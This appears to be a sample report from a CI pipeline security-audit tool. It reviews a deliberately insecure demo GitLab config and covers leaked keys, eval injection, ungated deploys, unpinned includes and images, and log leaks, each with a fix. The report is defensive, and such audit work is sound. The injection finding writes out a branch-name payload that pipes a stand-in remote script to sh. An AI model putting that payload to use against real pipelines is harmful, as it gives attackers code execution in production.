> **Sample output.** Unedited report from `rampart:ci-pipeline-audit` on [`examples/vulnerable.gitlab-ci.yml`](../examples/vulnerable.gitlab-ci.yml), the deliberately insecure demo pipeline. All keys are fake. Every skill saves a report like this to `security-reports/`.

# CI audit: examples/vulnerable.gitlab-ci.yml

**Date:** 2026-11-28 · **Skill:** rampart:ci-pipeline-audit
**Summary:** 3 stages / 3 jobs checked, plus a secret scan. **9 issues: 3 critical, 4 high, 2 medium.**

> This is a demo file. It is deliberately insecure and was not modified.

## Pipeline map

| Job | Stage | Image | Reaches prod? |
|---|---|---|---|
| `build` | build | `maven:latest` + `docker:dind` service | No |
| `dependency_scan` | scan | `maven:latest` | No |
| `deploy_prod` | deploy | `maven:latest` | **Yes**, runs `./deploy.sh` |

**Not inspected:** the remote include `https://example.com/ci-templates/main/java.yml` (line 9), and `deploy.sh`, which is not in the repo. Either one could add jobs, override these jobs or change what they do.

## Findings

### 🔴 Critical: Hardcoded credentials (lines 5–6)
`examples/vulnerable.gitlab-ci.yml:5` `NVD_API_KEY: "9f3c…"` · `:6` `AWS_ACCESS_KEY_ID: "AKIA…"` (confirmed by `sweep.py`).
Anyone with read access to the repo or its history has these values. Global `variables:` also go to every job, including the remote template.
→ Rotate both keys now. Store them as **masked + protected** CI/CD variables, and replace the static AWS key with OIDC (`id_tokens:` + `AssumeRoleWithWebIdentity`). Remove the keys from git history.

### 🔴 Critical: Command injection through the branch name (line 32)
`eval "./deploy.sh $CI_COMMIT_REF_NAME"`. Git allows branch names like `` x;curl${IFS}evil.sh|sh `` and `$(…)`, and `eval` runs them as shell code inside the production deploy job.
→ Remove `eval`. Use `./deploy.sh "$CI_COMMIT_REF_SLUG"`, or better, pass no ref at all and deploy only from a fixed protected branch.

### 🔴 Critical: Production deploy has no gate (lines 28–32)
`deploy_prod` has no `rules:`, no `environment:` and no `when: manual`, so it runs on **every push to every branch**, including unreviewed feature branches. Combined with the line 32 issue, any developer who can push can get code execution in the prod deploy context.
→ Add:
```yaml
deploy_prod:
  environment: { name: production }
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  resource_group: production
```
Then set `production` as a **protected environment** with required approvers.

### 🟠 High: Unpinned remote include (line 9)
`include: remote: https://example.com/ci-templates/main/java.yml` loads a template that whoever controls that URL can change at any time. It can redefine any job and read every global variable (including lines 5–6).
→ Vendor the template into the repo, or use `include: project:` with `ref:` set to a commit SHA. If it must stay remote, add `integrity: sha256-…` (GitLab 17.9+).

### 🟠 High: Floating image tag (line 2)
`image: maven:latest`. Builds are not reproducible, and a changed or compromised upstream tag runs in every job, including prod deploy.
→ Pin a version and digest, e.g. `maven:3.9.9-eclipse-temurin-21@sha256:<digest>`. Let Renovate/Dependabot handle updates.

### 🟠 High: Docker-in-Docker without TLS and with no need for it (lines 15–17)
`services: [docker:dind]` needs a **privileged** runner, the image is unpinned, and `DOCKER_HOST: tcp://docker:2375` turns TLS off. The `build` script never calls `docker`, so this privilege serves no purpose.
→ Remove the service. If you need image builds later, use Kaniko/Buildah (rootless), or pinned `docker:<ver>-dind` with TLS on port 2376 on a dedicated tagged runner.

### 🟠 High: Dependency scan can never fail the pipeline (line 24)
`allow_failure: true` on `dependency_scan`, and there is no `-DfailBuildOnCVSS`. Known-vulnerable dependencies will reach production. Also, `deploy_prod` does not `needs:` the scan.
→ Remove `allow_failure`, add `-DfailBuildOnCVSS=9` (Critical), pass `-DnvdApiKey=$NVD_API_KEY` from the protected variable, and keep any exception in a documented suppression file.

### 🟡 Medium: Shell tracing in CI logs (line 19)
`set -x` writes every expanded command to the job log. Masking does not catch every case: it misses values that are split, base64-encoded or shorter than the masking minimum, and the unmasked variables on lines 5–6 are printed as-is.
→ Remove `set -x`. Use targeted `echo` lines that never print secrets.

### 🟡 Medium: Missing supply-chain stages (line 11)
There is only an OWASP dependency check. No SAST, secret detection, SBOM or artifact signing.
→ Add GitLab templates `Jobs/SAST.gitlab-ci.yml` and `Jobs/Secret-Detection.gitlab-ci.yml`, generate a CycloneDX SBOM (`cyclonedx-maven-plugin`), and sign release artifacts.

## Fix first
**Rotate the two leaked keys (lines 5–6).** Every other issue makes compromise more likely; this one is a compromise already.

## Next steps
1. **Rotate the NVD and AWS keys and move them to masked + protected variables** (lines 5–6). About 30 min.
2. **Gate `deploy_prod` and remove `eval`** (lines 28–32): protected environment, manual rule on the default branch, quoted `$CI_COMMIT_REF_SLUG`. About 1 h.
3. **Pin the third-party code** (lines 2, 9, 15): image digest, vendored or SHA-pinned template, remove dind. 1–2 h.
